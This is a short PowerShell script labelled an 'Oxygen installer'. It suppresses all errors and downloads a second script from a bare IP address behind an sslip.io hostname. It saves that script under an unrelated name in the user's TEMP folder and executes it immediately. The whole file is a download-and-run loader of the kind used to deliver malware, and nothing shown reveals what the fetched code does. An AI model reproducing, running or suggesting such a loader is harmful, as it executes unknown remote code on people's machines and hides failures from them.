# Oxygen installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Oxygen loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Oxygen.ps1' -OutFile $p
& $p
